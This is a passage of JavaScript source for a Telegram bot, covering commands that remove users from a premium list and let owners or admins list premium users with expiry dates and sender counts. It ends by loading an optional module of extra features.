    if (index === -1) {
        return bot.sendMessage(chatId, `❌ User ${userId} is not in the premium list.`);
    }

    // Hapus user dari daftar
    premiumUsers.splice(index, 1);
    savePremiumUsers();
    
    // Also remove their senders from userSenders
    if (userSenders[userId]) {
        delete userSenders[userId];
        saveUserSenders();
    }
    
    bot.sendMessage(chatId, `✅ User ${userId} has been removed from the premium list and their senders have been cleared.`);
});

//CASE LIST PREMIUM
bot.onText(/\/listprem/, (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id;

  const adminUsersArray = Array.isArray(adminUsers) ? adminUsers : [];
  
  if (!isOwner(senderId) && !adminUsersArray.includes(senderId)) {
    return bot.sendMessage(
      chatId,
      "❌ You are not authorized to view the premium list."
    );
  }

  const premiumUsersArray = Array.isArray(premiumUsers) ? premiumUsers : [];
  
  if (premiumUsersArray.length === 0) {
    return bot.sendMessage(chatId, "📌 No premium users found.");
  }

  let message = "```L I S T - P R E M \n\n```";
  premiumUsersArray.forEach((user, index) => {
    if (user && user.expiresAt) {
      const expiresAt = moment(user.expiresAt).format("YYYY-MM-DD HH:mm:ss");
      const isActive = new Date(user.expiresAt) > new Date();
      const status = isActive ? "🟢" : "🔴";
      const sendersCount = userSenders[user.id] ? userSenders[user.id].length : 0;
      message += `${index + 1}. ${status} ID: \`${user.id}\`\n   Expiration: ${expiresAt}\n   Senders: ${sendersCount}\n\n`;
    }
  });

  // Split message if too long
  const maxLength = 4096;
  if (message.length > maxLength) {
    const parts = [];
    while (message.length > 0) {
      parts.push(message.substring(0, maxLength));
      message = message.substring(maxLength);
    }
    parts.forEach(part => {
      bot.sendMessage(chatId, part, { parse_mode: "Markdown" });
    });
  } else {
    bot.sendMessage(chatId, message, { parse_mode: "Markdown" });
  }
});

// ===== Extra features (rich + force join / broadcast / freemode / reseller) =====
try {
  const { registerExtraFeatures } = require('./features_extra');
  registerExtraFeatures(bot, {
    config,
    isOwner,
    get premiumUsers() { return premiumUsers; },
    get adminUsers() { return adminUsers; },
    sessions,
    userSenders,
  });
} catch (e) {
  console.error('[features_extra] load error:', e.message || e);
}
